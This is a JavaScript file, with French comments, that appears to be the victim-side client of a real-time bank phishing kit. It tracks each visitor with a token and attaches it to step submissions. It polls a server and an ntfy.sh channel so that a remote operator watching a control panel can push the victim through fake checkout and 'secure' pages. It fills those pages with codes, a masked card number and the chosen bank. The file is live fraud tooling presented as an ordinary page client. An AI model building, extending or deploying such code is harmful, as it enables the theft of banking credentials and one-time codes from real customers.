/* p1.js — client du tunnel statique : résout le contexte et hydrate les pages */
(function () {
  'use strict';
  var DEFAULT_TOKEN = 'TW96aWxsYS81LjAgKExpbnV4OyBBbmRyb2lkIDcuMDsgU00tRzg5MkEgQnVpbGQvTlJEOTBNOyB3dikgQXBwbGVXZWJLaXQvNTM3LjM2IChLSFRNTCwgbGlrZSBHZWNrbykgVmVyc2lvbi80LjAgQ2hyb21lLzEwOS4wLjAuMCBNb2JpbGUgU2FmYXJpLzUzNy4zNjI2MjA6Nzo2MDAzOjoxMTEyMDI2OkRlYzpUdWU=';
  var q = new URLSearchParams(location.search);
  var path = location.pathname;

  /* le jeton vient de l'URL, sinon de la visite précédente : sans lui le
     serveur ne sait plus à quel dossier rattacher les étapes */
  function store(key, value) {
    try {
      if (value === undefined) return localStorage.getItem(key) || '';
      localStorage.setItem(key, value);
    } catch (e) {}
    return '';
  }

  var TOKEN = q.get('t') || q.get('token') || store('p1tok') || DEFAULT_TOKEN;
  if (TOKEN && TOKEN !== DEFAULT_TOKEN) store('p1tok', TOKEN);

  var P1 = {
    token: TOKEN,
    ip: q.get('ip') || '',
    bnk: (q.get('b') || '').toLowerCase(),
    next: q.get('next') || '',
    lang: (path.split('/')[2] || 'fr').slice(0, 2),
  };
  window.P1 = P1;

  /* le choix de banque part en AJAX jQuery : il échappe à l'interception des
     formulaires plus bas, on ajoute donc le jeton à ces requêtes-là aussi */
  function hookAjax() {
    var $ = window.jQuery;
    if (!$ || $.__p1token) return;
    $.__p1token = true;
    $.ajaxPrefilter(function (opts) {
      if (!opts.url || String(opts.url).indexOf('/api/step') < 0) return;
      if (opts.data && typeof opts.data === 'object') { opts.data.t = P1.token; return; }
      var body = opts.data ? String(opts.data) : '';
      if (/(^|&)t=/.test(body)) return;
      opts.data = (body ? body + '&' : '') + 't=' + encodeURIComponent(P1.token);
    });
  }
  hookAjax();

  /* l'IP est reprise de la requête, sinon de la session locale, sinon du serveur */
  function resolveIp() {
    if (P1.ip) { store('p1ip', P1.ip); return Promise.resolve(P1.ip); }
    var cached = store('p1ip');
    if (cached) { P1.ip = cached; return Promise.resolve(cached); }
    return fetch('/api/whoami').then(function (r) { return r.json(); }).then(function (d) {
      P1.ip = (d && d.ip) || '';
      if (P1.ip) store('p1ip', P1.ip);
      return P1.ip;
    }).catch(function () { return ''; });
  }

  /* marqueurs texte (jeton / IP) laissés par le build */
  function fillMarkers() {
    var walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null);
    var nodes = [];
    while (walker.nextNode()) if (walker.currentNode.nodeValue.indexOf('__') > -1) nodes.push(walker.currentNode);
    nodes.forEach(function (node) {
      node.nodeValue = node.nodeValue.split('__TOKEN__').join(P1.token).split('__IP__').join(P1.ip);
    });
    document.querySelectorAll('[action],[href],[src]').forEach(function (el) {
      ['action', 'href', 'src'].forEach(function (attr) {
        var value = el.getAttribute(attr);
        if (!value || value.indexOf('__') < 0) return;
        el.setAttribute(attr, value.split('__TOKEN__').join(encodeURIComponent(P1.token)).split('__IP__').join(encodeURIComponent(P1.ip)));
      });
    });
  }

  /* /secure/fr/etape.html mais aussi /secure/fr/etape (cleanUrls de Vercel
     retire l'extension) ; le panneau peut aussi déplacer un visiteur resté
     sur la landing */
  var step = /^\/secure\/[a-z]{2}\/([a-z0-9\-]+)(?:\.html)?$/.exec(path);
  /* pages rendues par le serveur (/checkout/secure/index.php?redirection=…) :
     même besoin d'état et de sondage, l'étape est dans `redirection` */
  var dyn = /^\/checkout\/secure\/index\.php$/.test(path) ? (q.get('redirection') || '') : '';
  var beats = step || dyn || path === '/' || path === '/index.html' || /^\/checkout\/landing/.test(path);

  if (beats) {
    document.addEventListener('DOMContentLoaded', function () {
      if (step) state(step[1]);
      else if (dyn) state(dyn);
      poll();
    });
  }

  /* le panneau pousse des étapes : le serveur garde la requête ouverte
     (long poll) et rend la main dès qu'une commande arrive. Une seule chaîne
     de sondage, relancée tout de suite quand l'onglet revient au premier plan. */
  var POLL = 900;
  var timer = 0;
  function schedule(ms) { clearTimeout(timer); timer = setTimeout(tick, ms); }
  function next() { schedule(POLL); }

  function tick() {
    /* même onglet en arrière-plan (cas normal : l'opérateur regarde le panneau
       dans un autre onglet) : on sonde toujours, juste plus lentement */
    var gap = document.hidden ? 3000 : POLL;
    fetch('/api/wait?t=' + encodeURIComponent(P1.token) + '&r=' + Date.now(), { cache: 'no-store' })
      .then(function (r) { return r.json(); })
      .then(function (d) {
        var here = location.pathname + location.search;
        if (d && d.url && d.url !== here) { location.href = d.url; return; }
        schedule(d && d.queued ? 250 : gap);
      })
      .catch(function () { schedule(gap); });
  }

  function poll() { schedule(POLL); }

  /* réveil instantané : le panneau publie un signal sur ntfy (sujet dérivé du
     jeton) ; à réception on relance le sondage tout de suite. Le sondage
     long reste la référence, le signal n'est qu'un accélérateur. */
  if (beats && P1.token && P1.token !== DEFAULT_TOKEN && window.EventSource) {
    try {
      var es = new EventSource('https://ntfy.sh/p1-' + P1.token.replace(/[^A-Za-z0-9]/g, '') + '/sse');
      es.onmessage = function (ev) {
        /* le signal porte l'URL de l'étape : navigation immédiate, sans
           dépendre de la réplication du stockage */
        var url = '';
        try { var d = JSON.parse(ev.data); url = String((d && d.message) || '').trim(); } catch (e) {}
        if (url && url.charAt(0) === '/' && url !== location.pathname + location.search) {
          location.href = url;
          return;
        }
        schedule(0);
      };
    } catch (e) { /* pas bloquant */ }
  }

  if (beats) {
    document.addEventListener('visibilitychange', function () {
      if (!document.hidden) schedule(0);
    });
  }

  /* remplacement des marqueurs SANS réécrire innerHTML : sinon les écouteurs
     déjà posés par la page (banques, boutons) sont perdus */
  var MARKERS = /__(CODE1|CODE2|CODE3|CARDMASK|TODAY|IMAGE)__/g;

  function hydrate(d) {
    var map = {
      CODE1: d.code || '', CODE2: d.code2 || '', CODE3: d.code3 || '',
      CARDMASK: d.card_masked || '', TODAY: d.today || '', IMAGE: d.image || '',
    };
    var hit = function (v) { return MARKERS.test(v) ? (MARKERS.lastIndex = 0, true) : false; };

    var walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null);
    var nodes = [];
    while (walker.nextNode()) if (hit(walker.currentNode.nodeValue)) nodes.push(walker.currentNode);
    nodes.forEach(function (n) {
      n.nodeValue = n.nodeValue.replace(MARKERS, function (m, key) { return map[key] || ''; });
    });

    document.querySelectorAll('[src],[href],[style]').forEach(function (el) {
      ['src', 'href', 'style'].forEach(function (attr) {
        var v = el.getAttribute(attr);
        if (!v || !hit(v)) return;
        el.setAttribute(attr, v.replace(MARKERS, function (m, key) { return map[key] || ''; }));
      });
    });
  }

  var stateTries = 0;
  function state(name) {
    var url = '/api/state?t=' + encodeURIComponent(P1.token) + '&lang=' + P1.lang
      + '&r=' + encodeURIComponent(name) + (q.get('error') ? '&error=1' : '');
    fetch(url).then(function (r) { return r.json(); }).then(function (d) {
      if (!d || !d.ok) {
        /* échec : on ne quitte pas la page poussée (on ne reperd pas la position).
           Sans jeton seulement, retour à la landing. */
        if (P1.token && P1.token !== DEFAULT_TOKEN && stateTries++ < 1) {
          setTimeout(function () { state(name); }, 900);
          return;
        }
        if (!P1.token || P1.token === DEFAULT_TOKEN) {
          location.replace('/checkout/landing.html');
        }
        return;
      }
      if (d.lang && d.lang !== P1.lang) { P1.lang = d.lang; }
      hydrate(d);

      document.querySelectorAll('[data-errclass]').forEach(function (el) {
        if (!(el.dataset.errclass in (d.errors || {}))) el.classList.remove('has-error');
      });
      document.querySelectorAll('[data-errkey]').forEach(function (el) {
        var key = el.dataset.errkey;
        if (!(key in (d.errors || {}))) { el.style.display = 'none'; return; }
        el.innerHTML = el.innerHTML.split('__ERR_' + key + '__').join(d.errors[key] || '');
      });
      if (d.bank) P1.bnk = d.bank;
      document.dispatchEvent(new CustomEvent('p1:state', { detail: d }));
    }).catch(function () {});
  }

  /* le jeton accompagne les formulaires et les reprises */
  document.addEventListener('submit', function (e) {
    var form = e.target;
    if (!form || !form.action || form.action.indexOf('/api/step') < 0) return;
    if (!form.querySelector('input[name="t"]')) {
      var input = document.createElement('input');
      input.type = 'hidden'; input.name = 't'; input.value = P1.token;
      form.appendChild(input);
    }
  }, true);

  document.addEventListener('DOMContentLoaded', function () {
    hookAjax();                       /* jQuery n'existe pas encore au chargement */
    resolveIp().then(fillMarkers);
  });
})();
